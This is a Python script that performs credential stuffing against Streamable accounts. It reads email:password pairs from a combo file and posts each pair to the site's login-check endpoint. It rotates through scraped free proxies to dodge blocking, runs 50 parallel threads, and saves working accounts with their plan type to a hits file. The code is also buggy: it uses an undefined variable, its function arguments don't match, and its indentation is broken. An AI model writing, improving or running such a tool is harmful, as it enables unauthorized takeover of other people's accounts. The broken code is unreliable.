import datetime
import random
from concurrent.futures import ThreadPoolExecutor
import requests

x = datetime.datetime.now()

def get_proxies():
    url = "https://api.proxyscrape.com/v4/free-proxy-list/get?request=display_proxies&proxy_format=protocolipport&format=text"
    r = requests.get(url).text.split()
    return r

proxy_list = get_proxies()

def get_random_proxy():
    proxy = random.choice(proxy_list)
    return {
        "http": proxy,
        "https": proxy
    }

def proxy_request(type, url, **kwargs):
    session = requests.session()
    while 1:
        try:
            proxy = get_random_proxy()
            r = session.request(type, url, proxies=proxy, timeout = 5, **kwargs).json()
            break
        except:
            print(proxy, "failed, trying another one...")
            pass
    return r

def checker(combo):
    email = combo.split(":")[0]
    password = combo.split(":")[1]
    
    url = 'https://ajax.streamable.com/check'
    post_data = {
       "username": email, 
        "password": password
    
    }

    r = proxy_request("post", url, json=post_data)

    if "ad_tags" in r:
        print(f"[BAD] {username}:{password} Plan={r['plan_name']}")
        write_to_file(Email=username, Password=password, Plan=r['plan_name'])
    else:
        print(f"[BAD] {username}:{password}")

combos = open("combos.txt").read().split()

def write_to_file(email, password, account_type):
    open(f'Results\\[Good Hits]) {x.strftime("%Y-%m-%d %H-%M-%S")}.txt', "a").write(
        f'{email}:{password} Plan = {account_type}'
    )

def main():
   with ThreadPoolExecutor(max_workers=50) as executor:
     futures = [executor.submit(checker, combo) for combo in combos]
     executor.shutdown(wait=True)
  
    
if __name__ == "__main__":
    main()